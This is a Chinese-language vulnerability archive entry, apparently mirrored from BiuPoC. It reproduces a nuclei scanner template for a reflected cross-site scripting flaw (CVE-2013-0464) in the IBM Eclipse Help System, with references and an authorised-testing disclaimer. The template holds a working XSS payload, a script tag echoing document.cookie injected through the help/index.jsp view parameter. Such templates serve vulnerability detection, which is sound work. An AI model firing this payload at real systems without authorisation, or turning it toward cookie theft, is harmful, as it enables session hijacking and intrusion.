---
title: 'eclipse-help-system-xss: IBM Eclipse Help System - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: IBM Eclipse Help System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ibm/eclipse-help-system-xss.yaml
biupoc_url: https://poc.biu.life/ti/fPSaMYX2KWeDE_JaNo37ZJ6Mz8hDoYraZFl1FCXdK025aoD2Gs2kGuXYgWNPyUTr1Nev1wTn4LpGhhPW8J3iDrdOXYMrjCogcqAOJJzzYesWG494Abo
references:
- https://www.ibm.com/support/pages/ibm-business-monitor-%E2%80%93-cross-site-scripting-security-vulnerability-local-help-system
- https://pentest-tools.com/vulnerabilities-exploits/ibm-eclipse-help-system-cross-site-scripting_25840
- https://exchange.xforce.ibmcloud.com/vulnerabilities/81060
- https://nvd.nist.gov/vuln/detail/CVE-2013-0464
- https://github.com/advisories/GHSA-mj55-6c5c-rwr4
- https://www.ibm.com/support/pages/security-bulletin-ibm-content-collector-eclipse-help-system-cross-site-scripting-vulnerability-cve-2013-0464
- https://s4e.io/tools/ibm-eclipse-help-system-cross-site-scripting
- https://www.cve.org/CVERecord?id=CVE-2013-0464
- https://www.cvedetails.com/cve/CVE-2013-0464/
- https://vigilance.fr/vulnerability/IBM-Eclipse-Help-System-Cross-Site-Scripting-via-iehs-war-11687
- https://exchange.xforce.ibmcloud.com/vulnerabilities/88056
- https://bugs.eclipse.org/bugs/show_bug.cgi?id=271049
---

# eclipse-help-system-xss: IBM Eclipse Help System - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fPSaMYX2KWeDE_JaNo37ZJ6Mz8hDoYraZFl1FCXdK025aoD2Gs2kGuXYgWNPyUTr1Nev1wTn4LpGhhPW8J3iDrdOXYMrjCogcqAOJJzzYesWG494Abo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：IBM Eclipse Help System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

IBM Eclipse Help System 6.1.0 through 6.1.0.6, 6.1.5 through 6.1.5.3, 7.0 through 7.0.0.2, and 8.0 prior to 8.0.0.1 contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site.

## PoC

```yaml
id: eclipse-help-system-xss

info:
  name: IBM Eclipse Help System - Cross-Site Scripting
  author: pikpikcu
  severity: high
  description: IBM Eclipse Help System 6.1.0 through 6.1.0.6, 6.1.5 through 6.1.5.3, 7.0 through 7.0.0.2, and 8.0 prior to 8.0.0.1 contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site.
  reference:
    - https://packetstormsecurity.com/files/131924/IBM-Eclipse-Help-System-IEHS-Cross-Site-Scripting.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    max-request: 1
  tags: ibm,xss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/help/index.jsp?view=%3Cscript%3Ealert(document.cookie)%3C/script%3E"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "<script>alert(document.cookie)</script>"
          - "file not found"
        condition: and
        part: body

      - type: word
        words:
          - "text/html"
        part: header
# digest: 490a0046304402203a1ca25cefd461f3af4435aa3948ddecbc379b4b5409fd9c15c0dd1914b2aa0d022010ada8e734c4be50cf7b1b824deba4487db3bd044fdbd9c681e369e651d909c4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_eclipse-help-system-xss-ibm-eclipse-help-system-cross-site-scripting.yaml`](../../pocs/2025/2025_eclipse-help-system-xss-ibm-eclipse-help-system-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ibm/eclipse-help-system-xss.yaml
- https://www.ibm.com/support/pages/ibm-business-monitor-%E2%80%93-cross-site-scripting-security-vulnerability-local-help-system
- https://pentest-tools.com/vulnerabilities-exploits/ibm-eclipse-help-system-cross-site-scripting_25840
- https://exchange.xforce.ibmcloud.com/vulnerabilities/81060
- https://nvd.nist.gov/vuln/detail/CVE-2013-0464
- https://github.com/advisories/GHSA-mj55-6c5c-rwr4
- https://www.ibm.com/support/pages/security-bulletin-ibm-content-collector-eclipse-help-system-cross-site-scripting-vulnerability-cve-2013-0464
- https://s4e.io/tools/ibm-eclipse-help-system-cross-site-scripting
- https://www.cve.org/CVERecord?id=CVE-2013-0464
- https://www.cvedetails.com/cve/CVE-2013-0464/
- https://vigilance.fr/vulnerability/IBM-Eclipse-Help-System-Cross-Site-Scripting-via-iehs-war-11687
- https://exchange.xforce.ibmcloud.com/vulnerabilities/88056
- https://bugs.eclipse.org/bugs/show_bug.cgi?id=271049
